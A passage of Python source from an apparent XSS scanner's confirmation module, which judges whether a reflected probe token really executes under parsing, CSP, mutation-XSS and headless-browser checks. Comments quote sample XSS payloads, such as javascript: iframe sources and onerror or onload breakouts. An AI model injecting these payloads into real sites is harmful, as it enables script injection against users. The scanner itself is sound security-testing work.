        soup = BeautifulSoup(response_text, _bs_parser())
        token_attr_host = _attribute_hosting_token(soup, token)
        verdict = _structural_confirm(soup, token, csp_blocks,
                                      response_headers, response_text,
                                      response_url=response_url)
        if verdict is not None:
            return verdict
    except Exception:
        pass

    # -- Template-expression reflection ({{ ... token ... }}): a reflected
    #    Angular/Vue/Handlebars expression is itself the sink. --
    if re.search(r"\{\{[^}]*" + re.escape(token) + r"[^}]*\}\}", response_text):
        return {"confirmed": True, "context": "template_angular",
                "detail": "token reflected inside {{ }} template expression"}

    # -- Conservative fallback: is an executable sink genuinely adjacent? ---
    # CSP gate applies to the fallback too -- and it has to be the AND of both
    # families, because this path cannot say which delivery form the adjacency
    # implies.  Refuting on the <script> answer alone would drop a reflected
    # handler that the policy still lets run.
    if csp_blocks and _csp_blocks_attr(response_headers, response_text):
        return {"confirmed": False, "context": "script_block",
                "detail": "token reflected but CSP blocks inline execution"}

    # RCDATA gate (raw text): if the token is inside <textarea>/<title>/<xmp>
    # in the raw HTML, browsers treat it as text regardless of what it looks like.
    if _in_rcdata_raw(response_text, idx):
        return {"confirmed": False, "context": "html_element",
                "detail": "token reflected inside RCDATA element (inert text)"}

    info = ctx._analyze_at(response_text, idx, token)
    c = info["context"] if info else None
    # Phase 168: the raw-text fallback cannot tell markup from an attribute
    # VALUE.  A payload such as data:text/html,<script>TOKEN</script> reflected
    # into ANY attribute reads as "token inside a <script> element" to a text
    # scan, and was confirmed -- while the browser keeps that text inside the
    # attribute and parses no script at all (measured: img.src / script.src /
    # link.href with such a value execute nothing).  If the parsed tree shows
    # the token living in an attribute, do not let a markup-shaped context
    # confirm it: URL/handler contexts are handled by the structural pass.
    # ``srcdoc`` is the exception: its value IS parsed as a document, so a
    # token inside it genuinely is markup (measured: iframe.srcdoc executes).
    srcdoc_host = bool(token_attr_host and token_attr_host.endswith("[srcdoc]"))
    if token_attr_host is not None and not srcdoc_host and c in (
            "script_block", "script_string_dq", "script_string_sq",
            "svg_context", "cdata", "html_element",
            # url_javascript / meta_refresh are decided by the STRUCTURAL pass
            # (Phase 168: element-aware).  Letting the raw fallback re-confirm
            # them here is how <img src=javascript:...> stayed confirmed after
            # the structural rule had already refused it.
            "url_javascript", "meta_refresh"):
        return {"confirmed": False, "context": c,
                "detail": f"token lives inside the {token_attr_host} "
                          f"attribute value; the markup-looking text around it "
                          f"is not parsed as markup (URL/handler sinks are "
                          f"judged structurally)"}
    executable = c in (
        "script_block", "script_string_dq", "script_string_sq",
        "event_handler", "url_javascript", "svg_context",
        "meta_refresh", "template_angular", "cdata",
    ) and _fallback_executable(response_text, idx, token, c)

    # -- mXSS mutation check (Phase 16) ---------------------------------
    # If the single-pass parse did not confirm, check whether the page
    # contains a *mutating sink* (e.g. ``<svg><style>``, ``<noscript>``,
    # ``<math><mtext>``) that would cause a browser's HTML parser to
    # re-interpret the reflected token as executable code on a second
    # parse pass.  This is the core mXSS mechanism -- a single-pass
    # parser (like the one above) cannot see it, so without this check
    # all mXSS payloads are falsely reported as non-executable.
    if not executable:
        verdict = _mxss_confirm(response_text, token, idx)
        if verdict is not None:
            return verdict

    return {
        "confirmed": executable,
        "context": c,
        "detail": f"token reflected in context '{c}'"
                  + ("" if executable else " (escaped / non-executable)"),
    }


def _structural_confirm(soup, token: str, csp_blocks: bool,
                        response_headers: dict | None,
                        html: str | None = None,
                        response_url: str | None = None) -> dict | None:
    """Authoritative BeautifulSoup-based confirmation (verify_semantic
    steps 1-4).  Returns a verdict dict or None when no structural sink
    matched and parsing should fall through to the raw-text fallback."""
    # Phase 267: policies declared AFTER the injected token must not be
    # consulted -- a <meta CSP> parsed later cannot block a script that
    # already ran while the document was streaming.  Header policies are
    # unaffected; only the body copy is truncated at the token position.
    csp_html = html
    if html:
        _tok_pos = html.find(token)
        if _tok_pos >= 0:
            csp_html = html[:_tok_pos]
    # Phase 268: for CSP ``script-src 'self'``, establish that the page
    # already loads a pre-existing same-origin external script (nonce-level3
    # loads /js/app.js).  A raw reflection on a page with only our injected
    # script is not enough proof of a same-origin script sink.
    self_anchor_ok = False
    if response_url:
        try:
            _bp = urllib.parse.urlsplit(response_url)
            _bport = _bp.port or (443 if (_bp.scheme or "").lower() == "https"
                                  else 80)
            _borigin = ((_bp.scheme or "").lower(),
                        (_bp.hostname or "").lower(), _bport)
            for _ts in soup.find_all("script"):
                _es = _ts.get("src")
                if not (isinstance(_es, str) and _es and token not in _es):
                    continue
                _ep = urllib.parse.urlsplit(
                    urllib.parse.urljoin(response_url, _es))
                _eport = _ep.port or (
                    443 if (_ep.scheme or "").lower() == "https" else 80)
                if ((_ep.scheme or "").lower(),
                        (_ep.hostname or "").lower(),
                        _eport) == _borigin:
                    self_anchor_ok = True
                    break
        except Exception:
            self_anchor_ok = False
    # 1) token inside a real <script> element's text (or an external src
    #    whose host a wildcard CSP allows -- Phase 267)
    for s in soup.find_all("script"):
        if _is_in_rcdata(s):
            continue
        if token in (s.get_text() or ""):
            # RCDATA guard: <script> inside textarea/title/xmp is inert
            # CSP guard: strict CSP blocks inline script execution.
            # Phase 36 exception: a script carrying a nonce declared in
            # the CSP header itself is allowed (nonce-leak exploit).
            if csp_blocks and not _script_nonce_allowed(
                    s, response_headers, csp_html):
                return {"confirmed": False, "context": "script_block",
                        "detail": "token in <script> but CSP blocks inline execution"}
            # JS string trapping: token inside a properly escaped string
            # literal is NOT executable code (e.g. var x = "...token...")
            script_text = s.get_text() or ""
            if _token_in_js_string(script_text, token):
                continue
            return {"confirmed": True, "context": "script_block",
                    "detail": "token reflected inside <script> element text"}
        _src = s.get("src")
        if (isinstance(_src, str) and token in _src
                and _external_script_allowed(
                    response_headers, csp_html, _src, response_url,
                    self_anchor_ok=self_anchor_ok)):
            return {"confirmed": True, "context": "external_script",
                    "detail": "token in external <script src> whose source "
                              "CSP explicitly allows"}

    # 2) token inside an event-handler attr, or a javascript: URI
    for tag in soup.find_all(True):
        # RCDATA guard: tags inside textarea/title/xmp are inert text
        if _is_in_rcdata(tag):
            continue
        for attr, val in tag.attrs.items():
            if isinstance(val, list):
                val = " ".join(val)
            if not isinstance(val, str):
                continue
            if attr.lower().startswith("on") and token in val:
                if _csp_blocks_attr(response_headers, csp_html):
                    return {"confirmed": False, "context": "event_handler",
                            "detail": f"token in {attr} but CSP blocks inline "
                                      "handler execution"}
                return {"confirmed": True, "context": "event_handler",
                        "detail": f"token reflected in {attr} handler"}
            # Phase 168: element-aware URL sinks.  Phase 167 measured, per
            # (element, attribute), whether a javascript: URL actually runs
            # (benchmark/sink_execution.py, headless Chromium):
            #
            #   iframe.src / frame.src   EXECUTES
            #   a.href / area.href       does not run without activation --
            #                            still a real XSS (a click is the
            #                            trigger), reported WITH
            #                            requires_activation
            #   img.src / link.href / script.src / base.href / embed.src /
            #   object.data / meta-refresh url=javascript: -> do NOT execute
            #
            # The old rule accepted ANY element's href/src, so
            # <img src=javascript:...> and <embed src=javascript:...> were
            # reported as "marker executed" while running nothing.
            if "javascript:" in val.lower() and token in val:
                el = (tag.name or "").lower()
                attr_l = attr.lower()
                if (el, attr_l) in _JS_URI_EXECUTES:
                    if csp_blocks and _csp_blocks_js_uri(response_headers, csp_html):
                        return {"confirmed": False, "context": "url_javascript",
                                "detail": "token in javascript: URI but CSP "
                                          "blocks script execution"}
                    return {"confirmed": True, "context": "url_javascript",
                            "detail": f"token reflected in {el}.{attr_l}"
                                      f"=javascript: URI"}
                if (el, attr_l) in _JS_URI_ACTIVATION:
                    if csp_blocks and _csp_blocks_js_uri(response_headers, csp_html):
                        return {"confirmed": False, "context": "url_javascript",
                                "detail": "token in javascript: URI but CSP "
                                          "blocks script execution"}
                    return {"confirmed": True, "context": "url_javascript",
                            "requires_activation": True,
                            "detail": f"token reflected in {el}.{attr_l}"
                                      f"=javascript: URI (runs when the user "
                                      f"activates it)"}
                # any other element/attribute: measured non-executing, so the
                # flow is noted and execution is NOT claimed.

    # 3) SVG/MathML on* handlers (bs4 may store as `/onload` after a slash)
    for tag in soup.find_all(True):
        if _is_in_rcdata(tag):
            continue
        for attr, val in tag.attrs.items():
            if isinstance(val, list):
                val = " ".join(val)
            if not isinstance(val, str):
                continue
            if attr.lower().lstrip("/").startswith("on") and token in val and attr.lower() != "on":
                if _csp_blocks_attr(response_headers, csp_html):
                    return {"confirmed": False, "context": "event_handler",
                            "detail": f"token in {attr} but CSP blocks inline "
                                      "handler execution"}
                return {"confirmed": True, "context": "event_handler",
                        "detail": f"token reflected in {attr} handler (svg/math)"}

    # 4) CSS context: token inside <style> text or a style= attribute that
    #    actually carries an executable CSS sink (expression()/javascript:/@import).
    #
    #    Phase 91: this branch used to ignore CSP entirely while the
    #    script_block / event_handler / url_javascript branches all honour
    #    it, so <svg><style><iframe src=javascript:alert(TOK)></style></svg>
    #    was confirmed even under script-src 'self'.  A ``javascript:`` sink
    #    reached through CSS is still script execution, so it is gated too.
    for s in soup.find_all("style"):
        txt = s.get_text() or ""
        if token in txt and re.search(
                r"expression\s*\(|javascript:|@import", txt, re.I):
            if "javascript:" in txt.lower() and _csp_blocks_js_uri(
                    response_headers, html):
                return {"confirmed": False, "context": "css_context",
                        "detail": "token in <style> javascript: sink but CSP "
                                  "blocks script execution"}
            return {"confirmed": True, "context": "css_context",
                    "detail": "token in <style> with expression()/javascript:/@import"}
    for tag in soup.find_all(True):
        style = tag.get("style")
        if isinstance(style, str) and token in style and re.search(
                r"expression\s*\(|javascript:|@import", style, re.I):
            if "javascript:" in style.lower() and _csp_blocks_js_uri(
                    response_headers, html):
                return {"confirmed": False, "context": "css_context",
                        "detail": "token in style= javascript: sink but CSP "
                                  "blocks script execution"}
            return {"confirmed": True, "context": "css_context",
                    "detail": "token in style= attr with expression()/javascript:/@import"}
    return None


# An on* attribute name.  \b keeps ``on`` from matching inside ``button``.
_ON_ATTR_RE = re.compile(r"\bon\w+\s*=", re.I)


_WS_CHARS = " \t\r\n\f\v"


def _value_owner_attr(tag: str, pos: int) -> str | None:
    """Name the attribute whose VALUE contains ``pos``; None between attrs.

    A tiny HTML tokenizer over one tag's text, because a browser's own
    rules decide what is an attribute and what is merely text:

    * ``value='&#x27; onmouseover=...'`` -- a QUOTED value is still open,
      so the handler belongs to ``value`` (html.escape'd breakout).
    * ``<img src=x/onerror=...>`` -- an UNQUOTED value is still open; ``/``
      does not terminate one, only whitespace does.  lxml agrees:
      ``src='x/onerror=alert(1)'`` and there is no onerror attribute.
    * ``<svg/onload=...>`` -- no value is open, so this returns None.
      lxml drops that attribute outright, which is exactly why the
      raw-text fallback exists.
    """
    i = 0
    n = len(tag)
    state = 0  # 0 = between attributes, 1 = quoted value, 2 = unquoted value
    quote = ""
    owner: str | None = None
    name_start: int | None = None
    while i < pos:
        ch = tag[i]
        if state == 1:
            if ch == quote:
                state, owner = 0, None
            i += 1
        elif state == 2:
            if ch in _WS_CHARS:
                state, owner = 0, None
            i += 1
        elif ch in _WS_CHARS:
            name_start = None
            i += 1
        elif ch == "=":
            owner = (tag[name_start:i].strip().lower()
                     if name_start is not None else "")
            j = i + 1
            while j < n and tag[j] in _WS_CHARS:
                j += 1
            if j < n and tag[j] in "\"'":
                quote, state, i = tag[j], 1, j + 1
            else:
                state, i = 2, j
        else:
            if name_start is None:
                name_start = i
            i += 1
    return owner if state else None


def _on_attr_is_real(tag: str, pos: int) -> bool:
    """True when the ``on*`` at ``pos`` sits at a genuine attribute boundary.

    ``&amp;`` in an earlier value opens nothing, so a real breakout such as
    ``<img src="a&amp;b" alt=x onmouseover=...>`` is still confirmed.
    """
    return _value_owner_attr(tag, pos) is None


# Attributes that carry a URI -- the only ones in which a javascript: sink
# is actually reached.  Anything else (``value``, ``alt``, ``title``) means
# the "src=javascript:" text is inert content of that attribute.
_URI_ATTRS = frozenset([
    "href", "src", "action", "formaction", "data", "poster", "background",
    "content", "cite", "longdesc", "usemap", "manifest", "srcdoc", "ping",
    "codebase", "profile", "icon", "xlink:href",
])

# Phase 128: attribute tokenizer for the mXSS exec-context check.  Quoted
# values are consumed atomically, so handler/URI text sitting inside ANOTHER
# attribute's value cannot masquerade as a live attribute.
_MXSS_ATTR_RE = re.compile(
    r'([a-zA-Z_:][-\w:.]*)\s*=\s*(?:"([^"]*)"|\'([^\']*)\'|([^\s>]+))')


def _marker_in_exec_context(response_text: str, token: str) -> bool:
    """True when the token sits where a browser would actually EXECUTE it.

    Phase 128: `_mxss_confirm` used to accept "the token appears somewhere
    AND the page carries a mutating sink".  ``mutation.analyze()``'s
    ``reflected`` flag is a bare substring test over the whole response, so
    an HTML-ESCAPED token sitting in a text node counted as reflected -- and
    any page with innerHTML/DOMParser in a script then produced a
    high-severity finding the moment the token showed up.  Execution needs
    one of:
      * a live ``<script>`` block containing the token, or
      * a REAL element attribute whose tokenised value carries the token --
        an ``on*`` handler, or a ``javascript:`` URI in a URI attribute.
    Escaped text is inert: ``&lt;img src=x onerror=alert(&#x27;TOK&#x27;)&gt;``
    starts no tag, and ``onerror=`` inside another attribute's quoted value
    is text, not an attribute.  (Same discipline as
    ``dom_clobber._real_tag_attr``.)
    """
    if not response_text or not token:
        return False
    for m in re.finditer(r"<script\b[^>]*>(.*?)</script>", response_text,
                         re.IGNORECASE | re.DOTALL):
        if token in m.group(1):
            return True
    for tag in re.finditer(r"<\s*[a-zA-Z][^>]*>", response_text):
        for m in _MXSS_ATTR_RE.finditer(tag.group(0)):
            name = m.group(1).lower()
            value = next((g for g in m.groups()[1:] if g is not None), "")
            if token not in value:
                continue
            if name.startswith("on"):
                return True
            if name in _URI_ATTRS and value.strip().lower().startswith(
                    "javascript:"):
                return True
    return False


def _event_handler_raw_confirmed(response_text: str, idx: int,
                                 token: str) -> bool:
    """Raw-text confirmation for the ``event_handler`` context.

    Used only when the structural (BeautifulSoup) pass found no real ``on*``
    attribute holding the token -- typically slash-form tags lxml drops
    (``<svg/onload=...>``).  Confirms when, *inside the tag that contains
    the token*, some ``on\\w+=`` is reachable from the tag opener without
    crossing a quote/angle entity, and the token sits after that handler.
    """
    start = response_text.rfind("<", 0, idx)
    if start == -1:
        return False
    end = response_text.find(">", idx)
    if end == -1:
        end = min(len(response_text), idx + 400)
    tag = response_text[start:end]
    if token not in tag:
        return False
    for m in _ON_ATTR_RE.finditer(tag):
        if not _on_attr_is_real(tag, m.start()):
            continue  # still inside a quoted value -- inert text
        if token in tag[m.end():]:
            return True
    return False


def _fallback_executable(response_text: str, idx: int, token: str,
                         c: str | None) -> bool:
    """Refine the raw-text classifier verdict with per-context guards.

    The regex classifier can be fooled by entity-encoded or trapped
    reflections; each guard here refuses to confirm when the reflection is
    provably inert.  Unknown contexts keep the classifier's verdict.
    """
    if c in ("script_string_dq", "script_string_sq", "script_block"):
        # Extra verification: ensure the token actually broke out of the JS
        # string and is in executable code position.  If it's still trapped
        # inside a properly escaped string assignment, don't confirm.
        # Extract the surrounding <script> block text for analysis.
        script_match = _extract_script_block(response_text, idx)
        if script_match and _token_in_js_string(script_match, token):
            return False
        return True
    if c == "html_element":
        # require an unbroken, unescaped <script>/<svg>/<tag on*= sink next to
        # the token. An escaped string like &lt;svg/onload= is text, not a tag,
        # so it must NOT confirm (prevents false positives on html.escape'd input).
        snippet = response_text[max(0, idx - 40): idx + 40]
        return bool(re.search(
            r"<script|<svg|<[a-zA-Z][^>]*\bon\w+\s*=", snippet, re.I))
    if c == "event_handler":
        # The structural parse (BeautifulSoup) did NOT find a real on* attr
        # with the token.  The regex fallback sees on*= text in the raw HTML,
        # but it might be inside an attribute VALUE (e.g. value="...onfocus=...").
        # Require that the on* pattern looks like a real attribute boundary:
        # preceded by whitespace or a tag opener, not by = or a quote char.
        #
        # Phase 84 relaxed this to let the token sit anywhere inside the on*
        # attribute VALUE (lxml drops attributes on slash-form tags such as
        # <svg/onload=...>).  That relaxation also re-admitted escaped
        # reflections: html.escape(quote=True) turns the breakout quote into
        # &#x27;, so  value='&#x27; onmouseover=alert(&#x27;TOK&#x27;)  is
        # inert attribute TEXT -- the quote never terminated anything -- yet
        # it matched.  Phase 91 therefore requires the handler to sit at a
        # real attribute boundary: see _on_attr_is_real(), which walks the
        # tag's quote state instead of pattern-matching, so it also rejects
        # UTF-7-style variants (+ACY- onmouseover=...) that carry no entity
        # at all.  A genuine breakout (<img src="a&amp;b" alt=
        # onmouseover=...>) is still confirmed -- &amp; does not open a value.
        return _event_handler_raw_confirmed(response_text, idx, token)
    if c in ("url_javascript", "meta_refresh"):
        # Phase 43 (async-benchmark FP): a literal ``javascript:`` substring
        # SURVIVES html.escape (letters are not encoded), so an
        # attribute-escaped reflection like
        #     value='&lt;iframe src=javascript:alert(&#x27;tok&#x27;)&gt;'
        # is inert attribute TEXT yet still trips the raw-text classifier
        # (it sees ``javascript:...token``).  A live href=javascript: URI
        # never carries entity-encoded boundaries, so confirming via the
        # raw-text fallback requires the preceding window to be free of
        # entities (the structural parse above has already validated real
        # href/src/content attributes with decoded values).
        return _uri_sink_raw_confirmed(response_text, idx, token)
    return True


def _uri_sink_raw_confirmed(response_text: str, idx: int, token: str) -> bool:
    """Raw-text confirmation for ``javascript:`` URI sinks.

    Phase 43 fixed the entity-encoded case -- a literal ``javascript:``
    survives html.escape, so

        value='&lt;iframe src=javascript:alert(&#x27;TOK&#x27;)&gt;'

    is inert attribute TEXT that still trips the raw-text classifier.
    Requiring "no entity in the preceding window" was not enough though:
    UTF-7-style transforms carry no entity at all, so

        value='+ADw-iframe src=javascript:alert+ADs-+ACY-TOK+ACY-+AD0-+AD4-'

    slipped straight through (observed as neg-escape-03 in the async
    matrix).  Both are the same mistake: the ``src=``/``href=`` in them is
    text belonging to some *other* attribute.  So the guard now asks which
    attribute's VALUE actually contains the sink and requires it to be a
    URI-carrying one (href/src/content/...).  The entity check is kept as
    defence in depth but narrowed to the enclosing tag, so a legitimate
    ``href="javascript:alert('a&amp;b')"`` is no longer rejected for the
    ``&amp;`` that appears *after* the scheme.
    """
    start = response_text.rfind("<", 0, idx)
    if start == -1:
        return False
    end = response_text.find(">", idx)
    if end == -1:
        end = min(len(response_text), idx + 400)
    tag = response_text[start:end]
    if token not in tag:
        return False
    for m in re.finditer(r"javascript\s*:", tag, re.I):
        if _value_owner_attr(tag, m.start()) not in _URI_ATTRS:
            continue  # text inside some non-URI attribute -- inert
        if re.search(r"&(?:lt|gt|quot|apos|#\d+|#x[0-9a-f]+|[a-z]+);",
                     tag[:m.start()], re.I):
            continue  # entity-encoded boundary -- the value never closed
        if token in tag[m.end():]:
            return True
    return False


def _mxss_confirm(response_text: str, token: str, idx: int) -> dict | None:
    """Phase 16 mXSS check: return a confirmed verdict when the page has a
    *mutating sink* that a browser's parse-serialize-reparse round-trip
    would turn into executable code, or None when not applicable."""
    try:
        from . import mutation as mxss_mod
        mxss_result = mxss_mod.analyze(response_text, token)
        if mxss_result.get("exploitable"):
            # Phase 128: "the token appears somewhere AND the page carries a
            # sink" is NOT mutation evidence.  analyze()'s `reflected` is a
            # bare substring test over the whole response, so an
            # HTML-ESCAPED token sitting in a text node counted as
            # "reflected" -- and then any page with innerHTML/DOMParser in a
            # script produced a high-severity `reflected` finding the moment
            # the token showed up.  That is the escaping-blind family again
            # (Phase 123), and it fired on the benchmark's escaping twin,
            # i.e. on every ordinary app that escapes its output.
            # Require the token to have actually landed in an EXECUTABLE
            # context in the served bytes: a live <script>, an on*= handler
            # value, or a javascript: URI.  The helper lives in this module
            # on purpose -- it must not depend on a module that is not part
            # of the repository.
            if not _marker_in_exec_context(response_text, token):
                return None
            # Phase 43 (async-benchmark FP): a polyglot payload carries
            # its OWN tag structure (<div id=x><script>...), so the
            # "mutating sink" the analyzer sees may be payload-internal
            # text, not page structure.  If the token is still trapped
            # inside a properly escaped JS string in the response, the
            # whole construction is inert — refuse to confirm.
            sm = _extract_script_block(response_text, idx)
            trapped = bool(sm and _token_in_js_string(sm, token))
            if not trapped:
                sinks = mxss_result.get("sinks", [])
                return {
                    "confirmed": True,
                    "context": "mutation_xss",
                    "detail": (
                        "token reflected near a mutating sink "
                        f"({', '.join(sinks[:2]) if sinks else 'unknown'}); "
                        "browser HTML parser would reinterpret as executable "
                        "on the parse-serialize-reparse round-trip"
                    ),
                }
    except Exception:
        pass  # mXSS analysis must not break the verifier
    return None


def verify_token_in_browser(url: str, token: str,
                            headers: dict | None = None,
                            auth_local_storage: dict | None = None,
                            timeout: int = 20,
                            tokens: list | None = None) -> dict:
    # Phase 245: ``tokens`` lets ONE render answer for every injected
    # variant.  Rendering per (variant, view) cost 24 variants x 8 views
    # x ~2.5s -- measured at well over 20 minutes for a single write face.
    # Injecting is cheap; rendering is not, so the loops are inverted.
    wanted = [t for t in ([token] if token else []) + list(tokens or [])
              if t]
    """Phase 244: did OUR stored token execute, or merely appear, on a page
    that renders itself in the browser?

    Stored confirmation until now was pure HTML: the viewer page was
    fetched and ``verify_semantic`` judged the response text.  That is
    blind to an SPA viewer, where the stored value is rendered by
    client-side code and never appears in the initial HTML -- so a real,
    executing stored XSS on an SPA route could not be confirmed at all.
    The same blind spot, measured: this is the confirmation the write-face
    pipeline needs on exactly the routes it just learned to visit.

    Two DISTINCT outcomes, deliberately not merged:

      * ``fired``    -- a dialog carried our token: the page EXECUTED it.
      * ``rendered`` -- the token is in the live DOM but nothing fired:
        delivery evidence only (it may be sitting in a text node).

    Returns a dict shaped like the other verifiers so callers can treat a
    missing browser exactly like any other unavailable check.
    """
    try:
        from .dom_engine import get_shared_browser
    except Exception:
        return {"available": False, "confirmed": False,
                "outcome": "unavailable",
                "detail": "playwright not installed; skipped"}
    import json as _json
    from urllib.parse import urlparse as _up
    page = None
    try:
        browser = get_shared_browser()
        page = browser.new_page()
        if headers:
            try:
                page.set_extra_http_headers(headers)
            except Exception:
                pass
        if auth_local_storage:
            origin = "{0.scheme}://{0.netloc}".format(_up(url))
            pairs = "; ".join(
                "try { window.localStorage.setItem(%s, %s); } catch (e) {}"
                % (_json.dumps(k), _json.dumps(v))
                for k, v in auth_local_storage.items())
            page.add_init_script(
                "if (location.origin === %s) { %s }"
                % (_json.dumps(origin), pairs))
        fired: list[str] = []
        page.on("dialog", lambda d: (fired.append(str(d.message)),
                                        d.dismiss()))
        page.goto(url, wait_until="commit", timeout=int(timeout * 1000))
        try:
            page.wait_for_timeout(1200)   # let the SPA render its route
        except Exception:
            pass
        hit = next((t for t in wanted
                    if any(t in m for m in fired)), None)
        if hit:
            return {"available": True, "confirmed": True, "outcome": "fired",
                    "detail": f"a dialog carried our token on {url}",
                    "token": hit}
        try:
            html = page.evaluate("document.documentElement.outerHTML") or ""
        except Exception:
            html = ""
        seen = next((t for t in wanted if t in html), None)
        if seen:
            return {"available": True, "confirmed": False,
                    "outcome": "rendered", "token": seen,
                    "detail": ("the token is in the live DOM but nothing "
                               f"fired -- delivery evidence only ({url})")}
        return {"available": True, "confirmed": False,
                "outcome": "not-found",
                "detail": f"the token never appeared in {url}"}
    except Exception as e:
        return {"available": False, "confirmed": False,
                "outcome": "error", "detail": f"{type(e).__name__}: {e}"}
    finally:
        if page is not None:
            try:
                page.close()
            except Exception:
                pass


def verify_headless(url: str, method: str, params: dict | None,
                    data: dict | None, headers: dict | None,
                    token: str, timeout: int = 20,
                    auth_local_storage: dict | None = None) -> dict:
    """Best-effort headless confirmation via Playwright. Returns status dict.

    For GET: encode params into the URL, set extra HTTP headers, then navigate.
    For POST: fetch the response via the request API and render it with
    ``page.set_content`` so the dialog handler can fire on the resulting page.

    Phase 38 (P1-6): reuses a thread-bound shared Chromium instead of
    launching a fresh browser for every confirmation (~1-2s saved each).

    Phase 237: ``auth_local_storage`` (key -> value) is seeded via an init
    script SCOPED to the target origin, mirroring dom_engine's Phase 150
    session replication.  Without it a SPA frontend that reads its session
    from localStorage renders the ANONYMOUS view during confirmation -- the
    Phase 236 Juice Shop measurement (localStorage.token = None under
    --login-token) is exactly this hole, on the confirmation layer too.
    """
    try:
        from .dom_engine import get_shared_browser
    except Exception:
        return {"available": False, "confirmed": False,
                "outcome": "unavailable",
                "detail": "playwright not installed; skipped"}

    from urllib.parse import urlencode
    page = None
    try:
        browser = get_shared_browser()
        page = browser.new_page()
        if auth_local_storage:
            # Seed BEFORE navigation, scoped to the target origin (an init
            # script runs in every frame; localStorage is per-origin).
            import json as _json
            from urllib.parse import urlparse as _up
            origin = "{0.scheme}://{0.netloc}".format(_up(url))
            pairs = "; ".join(
                "try { window.localStorage.setItem(%s, %s); } catch (e) {}"
                % (_json.dumps(k), _json.dumps(v))
                for k, v in auth_local_storage.items())
            page.add_init_script(
                "if (location.origin === %s) { %s }"
                % (_json.dumps(origin), pairs))
        fired: list[str] = []

        def on_dialog(dialog):
            fired.append(dialog.message)
            dialog.dismiss()

        page.on("dialog", on_dialog)
        if headers:
            try:
                page.set_extra_http_headers(headers)
            except Exception:
                pass
        if method.upper() == "POST":
            # Fetch the POST response via the request API, then render the
            # body in the page so scripts execute and dialogs fire.
            try:
                resp = page.context.request.post(
                    url, data=data or {}, params=params or {},
                    headers=headers or {}, timeout=timeout * 1000)
                body = resp.text() if hasattr(resp, "text") else ""
                page.set_content(body, timeout=timeout * 1000)
            except Exception as e:
                return {"available": True, "confirmed": False,
                        "outcome": "errored",
                        "detail": f"headless POST error: {e}"}
        else:
            full_url = url
            if params:
                sep = "&" if "?" in url else "?"
                full_url = url + sep + urlencode(params)
            page.goto(full_url, timeout=timeout * 1000)
        # Give scripts a moment to fire dialogs before closing.
        try:
            page.wait_for_load_state("domcontentloaded",
                                     timeout=timeout * 1000)
        except Exception:
            pass
        # Phase 193: synthetic interaction dispatch.  Requires-interaction
        # payloads (onpointerdown/onclick/... from the interaction_events
        # corpus) are live attributes once reflected; a browser never clicks
        # by itself, so without this the dialog can only fire for load-time
        # handlers.  Dispatch the bounded event set on the token-bearing
        # elements, give sinks a beat, THEN judge the dialogs.
        try:
            from .dom_engine import interaction_dispatch_js
            page.evaluate(interaction_dispatch_js(token))
            page.wait_for_timeout(300)
        except Exception:
            pass
        # Phase 46 (pentest-readiness): the previous rule
        # ``any(token in m) or len(fired) > 0`` confirmed ANY dialog as
        # execution -- a page that pops its own alert() (cookie banners,
        # debug hooks, anti-bot warnings) turned into a false "confirmed"
        # finding in the client report.  Confirmation now REQUIRES the
        # dialog message to carry the unique probe token.
        token_hit = [m for m in fired if token in m]
        confirmed = bool(token_hit)
        # Evidence screenshot: captures the executing page (dialogs are
        # dismissed by the handler, so this is the page state right after
        # execution).  Returned as base64 PNG so the HTML report can embed
        # it self-contained.
        screenshot_b64 = None
        try:
            raw = page.screenshot(type="png")
            if raw and len(raw) <= 2 * 1024 * 1024:   # 2 MB guard
                import base64 as _b64
                screenshot_b64 = _b64.b64encode(raw).decode("ascii")
        except Exception:
            screenshot_b64 = None
        if confirmed:
            detail = f"dialogs fired carrying the probe token: {token_hit}"
        elif fired:
            detail = (f"dialogs fired but NONE carried the probe token "
                      f"({fired}) -- the dialog came from the page itself, "
                      f"NOT the payload; not confirmed")
        else:
            detail = "no dialog"
        # `outcome` exists because `confirmed: False` covers two opposite
        # statements: "the browser ran the page and the payload did NOT execute"
        # (evidence against the finding) and "the browser never got to look"
        # (no evidence at all).  Grading confidence needs that distinction;
        # `detail` has carried it in prose since Phase 46, and prose cannot be
        # branched on.
        result = {"available": True, "confirmed": confirmed,
                  "outcome": "fired" if confirmed else "not-fired",
                  "detail": detail}
        if screenshot_b64:
            result["screenshot_b64"] = screenshot_b64
        return result
    except Exception as e:  # pragma: no cover
        return {"available": True, "confirmed": False,
                "outcome": "errored",
                "detail": f"headless run error: {e}"}
    finally:
        # Pages are disposable; the shared browser is NOT closed.
        if page is not None:
            try:
                page.close()
            except Exception:
                pass
